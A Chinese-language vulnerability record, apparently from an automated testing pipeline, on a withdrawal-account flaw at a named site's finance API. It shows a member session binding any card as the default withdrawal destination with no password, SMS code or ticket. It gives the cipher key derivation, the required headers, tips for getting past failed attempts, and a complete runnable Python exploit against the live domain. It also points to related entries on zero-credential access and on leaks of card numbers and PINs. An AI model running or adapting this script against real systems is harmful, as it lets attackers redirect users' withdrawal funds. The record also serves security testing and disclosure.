# siteCode 1565 payBindCard：持会话、零口令零短信零票据绑定默认提现收款账户
# 户名一致性只比对「账号自填 realName」⇒ 改个 name 即过

## 一句话
持有 accountType=2 正式会员会话，POST /hall/api/finance/certify/payBindCard 平铺 5 键
（name / number / bank / currencyCode / accountType）即可把任意自造卡写入并置为 **default=1 的默认提现收款账户**，
请求体不含任何 **提现口令 / 短信验证码 / withdrawalUUID 票据**，服务端也不做卡号-户名四要素核验。
唯一的「实名」相关门是 4105427「会员真实姓名不匹配」，但它是把请求 name 与该账号**注册时自填的 realName**
做字符串比对——realName 本身不经任何核验，账号持有人改个 name 即通过。

## 查重 / 合并说明
- 本条 = **kb#27554 的合并刷新**（同 code，同 handler，同 siteCode 1565）。原条目已实现「持会话无二次验证写入 + 三读口回读」，
  但明确留下缺口：「户名与实名强一致性未实测（被『已绑定银行卡』占位遮蔽，需先 deleteAccount 或换账号）」。
  finding#3033 用**新开账号 + 清洁基线**补齐了这条对照，并首次定位该门的具体错误码（4105427 / code 427）与信任锚（自填 realName）。
- 零凭据变体（token 头整字段删除）见 **kb#902**（siteCode 1386/1382/1565；1565 上落在站点级共享匿名 guest 身份）。
- 关联：kb#1128（bank 白名单）、kb#27382（头族缺项伪阴性）、kb#680 / kb#1247（同族读口回吐完整卡号与 PIN）。

## 前置条件（缺一不可）
1. accountType=2 的**正式会员会话**：头 `token: <session_key>`，另需与会话同源的 uid。
2. 该账号在目标维度（typeId=1 银行卡）**尚未绑卡** —— 否则再发恒回 41050「已绑定银行卡」，整类测试被遮蔽。
3. **chipher 信封**：AES-128-CBC / ZeroPadding；`IV = b"5421698523412578"`；
   `k2 = md5(session_key + uid)[:16]` → 取十六进制串前 16 个字符作为 16 字节 ASCII key；body = **裸 base64**(密文)。
4. 头族齐全：`siteCode: 1565` / `platformType: 5` / `currency: CNY` / `language: zh-CN` /
   `x-data-mode: chipher` / `Content-Type: text/plain` / `domain: <当次主站 domain>` /
   `x-object-id`（JSON 字符串，含 uid 与 init.device）/ browserfingerid / x-device / x-version / 完整浏览器 UA。
5. **必须直连**：`requests(trust_env=False)` 或 `curl --noproxy '*'`。走平台代理对该站族常 TLS EOF/断连，
   属代理故障，不是目标拒绝。
6. 只打 **api_domain** 的 `/hall/api/*`（响应带 `X-Env-Go-Biz-*` 头）；打主站前端域是 SPA 404/310B 假阴性。
7. `bank` 必须在该站 bank_en_all 白名单内：**CCB / CMB / BOC / PSBC / SPDB 在，ABC / ICBC 不在**（共 301 条）。
8. 卡号需 Luhn 合法，只用明显测试 BIN（6200000000000005 / 4000000000000002 / 4242424242424242）。

## 复现步骤（2026-11-12 14:19–14:26 UTC 全部实发实收）
账号：任务内自建 qzghyuilgp / uid=559772682（session_key 已脱敏）；卡：6200000000000005（Luhn 合法测试 BIN）；
两发对照间隔 ≥2.7s。

### 0) 取账号自报实名（决定 4105427 门能否通过）
```
POST /hall/api/member/user/info
body = chipher({"get_first_pay":false})
→ 200 / 172B
{"code":1,"msg":"返回成功","data":{"realName":"测名","userStatus":1}}
```
判据：`data.realName` 就是绑卡 `name` 必须逐字相等的字符串。它是注册时用户自填值，服务端在此不做任何核验。

### 1) 绑卡前清洁基线（排除「本来就有卡」的遮蔽）
```
POST /hall/api/finance/certify/withdrawInfoV3
body = chipher({})
→ 200 / 166316B
{"code":1,...,"accounts":[],"accountsV2":[],"pinNumber":"","pinNumberType":0,
 "withdrawMin":100,"withdrawMax":1000000}
```
判据：`accounts` 与 `accountsV2` 双空 ⇒ 后续成功绑卡不可能被旧卡占位遮蔽。

### 2) 阴性对照 / 门位定位（户名不一致）
```
POST /hall/api/finance/certify/payBindCard
body = chipher({"name":"测名丁","number":"6200000000000005","bank":"CCB",
                "currencyCode":"CNY","accountType":1})
→ 200 / 69B
{"errorCode":4105427,"code":427,"msg":"会员真实姓名不匹配"}
响应头：X-Env-Go-Biz-Finance-Center: 0
```
⇒ DTO 已被完整解析并进入 finance-center 的实名比对分支：**不是参数异常层、不是权限门、与口令/票据无关**。

### 3) 决定性一发（仅把 name 改为该账号自报 realName，其余字段逐字不变）
```
POST /hall/api/finance/certify/payBindCard
body = chipher({"name":"测名","number":"6200000000000005","bank":"CCB",
                "currencyCode":"CNY","accountType":1})
→ 200 / 748B；响应头 X-Env-Go-Biz-Finance-Center: 0 + X-Env-Go-Biz-Risk-Server: 0
解密：
{"code":1,"msg":"返回成功","data":{
  "id":8468521,"name":"测名","bankName":"中国建设银行","default":1,
  "account":"6200000000000005","typeId":1,"accountType":1,
  "withdrawTypeName":"银行卡","code":"CCB","currencyCode":"CNY",
  "card_last_four":"0005","pinNumberType":0,"pinNumber":"","stop":0,"bankStop":0}}
```
判据：
- `id` 服务端自增（真实落库）；
- `default=1` 服务端置位（绑完即默认提现收款账户）；
- `bankName` / `card_last_four` 由服务端按 `bank` 码与卡号计算（请求未传）⇒ 非回显、真实落库；
- **请求体零提现口令、零短信码、零 withdrawalUUID 票据**。

### 4) 独立读口回读（防单点自证）
```
- POST /hall/api/finance/certify/getUserBankCardList   body=chipher({})
  → 200/728B，data[0].id=8468521、account=完整卡号、default=1
- POST /hall/api/finance/certify/withdrawAccountInfo    body=chipher({"currencyCode":"CNY"})
  → 200/172B，data.accounts=[{"id":"8468521",...}]
- POST /hall/api/finance/certify/withdrawInfoV3         body=chipher({})
  → accounts[0] 与 accountsV2[0] 均 id=8468521 / default=1
```
三面一致 ⇒ 该卡已是提现资金的默认去向。

### 5) 41050「已绑定银行卡」的真实语义（对照，勿误判为拒绝）
```
再次 payBindCard（换卡号 4242424242424242 / 换户名 / 换行 / 带或不带 default:1）
→ 均 200/62B {"errorCode":41050,"code":0,"msg":"已绑定银行卡"}
其后 getUserBankCardList 不变（仍单条 id=8468521）⇒ 第二张卡未写入
```
⇒ 41050 = 业务层「该维度已有绑卡」占位，非 401/权限拒绝、非字段校验错误（字段错会点名具体字段）。
**这也解释了历史实例为何卡在 41050：不是门，而是账号先前的绑卡痕迹。**

### 6) withdrawInfoV3 站点规则快照（同轮回读）
- 顶层：withdrawMax=1000000、withdrawMin=100、withdrawTimes=0、isEnableChannel=true、withdrawClose.channelSwitch=true
- typeId=1「银行卡转账」：accountLimit=5、min=100、max=1000000、bindEnabled=true、deleteEnabled=false
- 其余渠道：typeId 15 NO钱包 / 7 三方钱包 / 2 支付宝 / 4 数字货币(USDT)
- 一致性坑：withdrawTypesV2 里同一 typeId=1 显示 bindEnabled=false、accountLimit=3，与 v1 的 true/5 矛盾
  ⇒ 以实测写面为准，不可用 V2 字段判死。

## 可运行复现脚本（python3 + pycryptodome + requests）
```python
# -*- coding: utf-8 -*-
# siteCode 1565 /hall/api/finance/certify/payBindCard：实名门对照 -> 绑定 -> 三读口回读
# deps: pip install pycryptodome requests；必须直连（trust_env=False）
import os, json, time, hashlib, base64
import requests, urllib3
from Crypto.Cipher import AES
urllib3.disable_warnings()

BASE = "https://houd87jiasu43.adkjlove.com"      # siteCode 1565 的 api_domain
SKEY = os.environ["SKEY"]                        # 自建正式会员会话（accountType=2），勿用他人会话
UID  = os.environ["UID"]                         # 与会话同源 uid
IV   = b"5421698523412578"
K2   = hashlib.md5((SKEY + UID).encode()).hexdigest()[:16]

H = {"siteCode": "1565", "domain": "<主站domain头值>", "platformType": "5", "currency": "CNY",
     "language": "zh-CN", "x-data-mode": "chipher", "Content-Type": "text/plain", "token": SKEY,
     "x-device": "1-1", "x-version": "7.6.53",
     "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36"}
S = requests.Session(); S.trust_env = False       # 必须直连：平台代理对该族常 TLS EOF

def zeropad(raw):
    return raw + b"\x00" * (-len(raw) % 16)

def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(K2.encode(), AES.MODE_CBC, IV).encrypt(zeropad(raw))).decode()

def dec(txt):
    s = txt.strip(); raw = base64.b64decode(s + "=" * (-len(s) % 4))
    pt = AES.new(K2.encode(), AES.MODE_CBC, IV).decrypt(raw)
    return json.loads(pt.rstrip(b"\x00").decode("utf-8", "replace"))

def call(tag, path, body):
    h = dict(H); h["timestamp"] = str(int(time.time()))
    r = S.post(BASE + path, headers=h, data=enc(body), timeout=30, verify=False)
    env = {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}
    print(f"== {tag} | {r.status_code} / {len(r.text)}B | {env}")
    print(json.dumps(dec(r.text), ensure_ascii=False)[:600])
    return dec(r.text)

# 0) 取自报实名
info = call("user/info", "/hall/api/member/user/info", {"get_first_pay": False})
real_name = info["data"]["realName"]
time.sleep(2.7)

# 1) 清洁基线
call("baseline", "/hall/api/finance/certify/withdrawInfoV3", {})
time.sleep(2.7)

CARD = {"number": "6200000000000005", "bank": "CCB", "currencyCode": "CNY", "accountType": 1}

# 2) 阴性对照：户名不一致
call("neg", "/hall/api/finance/certify/payBindCard", dict(CARD, name=real_name + "丁"))
time.sleep(2.7)

# 3) 正例：name == 自报 realName
call("bind", "/hall/api/finance/certify/payBindCard", dict(CARD, name=real_name))
time.sleep(2.7)

# 4) 三读口回读
call("r1", "/hall/api/finance/certify/getUserBankCardList", {})
time.sleep(2.7)
call("r2", "/hall/api/finance/certify/withdrawAccountInfo", {"currencyCode": "CNY"})
time.sleep(2.7)
call("r3", "/hall/api/finance/certify/withdrawInfoV3", {})
```

## 失败时的常见原因
1. **户名不一致 → 4105427「会员真实姓名不匹配」（code 427）**：先打 `member/user/info` 取 `data.realName`，
   name 必须与它**逐字**相同（含空格/生僻字）。该值在注册时由用户自填，不来自任何实名核验。
2. **62B / 41050「已绑定银行卡」**：该维度已有卡（业务占位，非权限拒绝）。先 `getUserBankCardList` 确认；
   可试 `deleteAccount(id)`，或直接换一个新开自建账号做清洁基线。
3. **打了主站前端域**：SPA 404/310B ⇒ 换 api_domain（或裸 IP + Host: <真实 vhost>）。
4. **头族不完整**：403/13B「403 forbidden」伪阴性；判据是响应里**没有 `X-Env-Go-Biz-*` 头**即未进业务网关。
5. **走平台代理**：TLS EOF / 连接中断 ⇒ `trust_env=False` / `--noproxy '*'` 直连。
6. **k2 派生错**：`md5(session_key + uid)[:16]`，取**十六进制串前 16 个字符**（不是字节切片），uid 必须与会话同源。
7. **bank 非白名单**：1565 上 ABC/ICBC 直接不行，用 CCB/CMB/BOC/PSBC/SPDB。
8. **卡号 Luhn 不合法**：服务端 DTO 校验会挡，用明显测试 BIN 并补校验位。
9. **信封形态错**：plain 回「解析包异常」；嵌套 HBC 形状（addAccountOldReqData…）不被认可，只认**平铺 DTO**。
10. **token 头填随机假值**被网关 410099 拦；零凭据变体需把 token 头**整字段删除**（见 kb#902）。

## 影响边界（诚实口径）
- **成立**：会话持有者无需提现口令 / 短信 / withdrawalUUID 即写入默认提现收款账户并真实落库；三读口一致；
  户名门仅比对账号自填 realName（错误的安全锚，账号持有人可自选字符串）⇒ **提现资金去向可被指定**。
- **未闭环/未做**：本轮零资金动作、未充值、未提交提现单 ⇒ 不能声称「资金已流出」（故 high 非 critical）。
  提现单（cashV3）侧的收款账户采信度、风控/审核人工复核等未验证。
- **证伪条件**：若同族站点在绑定前追加提现口令/短信/withdrawalUUID 校验（缺失即拒）则「零票据」不成立；
  若 name 与 realName 一致但服务端仍要求四要素/人脸/打款验证，则「仅字符串比对」不成立。

## 副作用声明（后续 worker 必读）
绑定是**真实落库写操作**。本实例在 siteCode 1565 该账号留下持久数据
（id=8468521、卡号 6200000000000005、姓名「测名」）。此后同维度再发 payBindCard 恒回 62B/41050「已绑定银行卡」，
遮蔽后续绑定测试 ⇒ 需换自建账号或先解绑。
只操自建账号 + 明显测试 BIN，姓名只用虚构值，绝不使用真实他人信息；零充值零提现零真实资金流转。

## 产物与溯源
- task#154 / finding_id=3033（本轮合并刷新）：
  `/root/artex/data/tasks/154/i111460/wdcash/{S4_payBindCard_B.json,S4b_payBindCard_B_realname.json,state.json}`；
  实测 2026-11-12 14:19–14:26 UTC，账号 qzghyuilgp / uid=559772682，卡 6200000000000005。
- 历史实例：finding_id=1932（本条原实例，uid=991930367，卡 4000000000000002，id=8138317）；
  finding_id=1957（kb#902 零凭据变体，guest 维度，id=8827745）。
- 关联：kb#902（零凭据变体）、kb#1128（bank 白名单）、kb#27382（头族伪阴性）、
  kb#680 / kb#1247（同族 getuserbankcardlist 零凭据回吐完整卡号与 PIN）。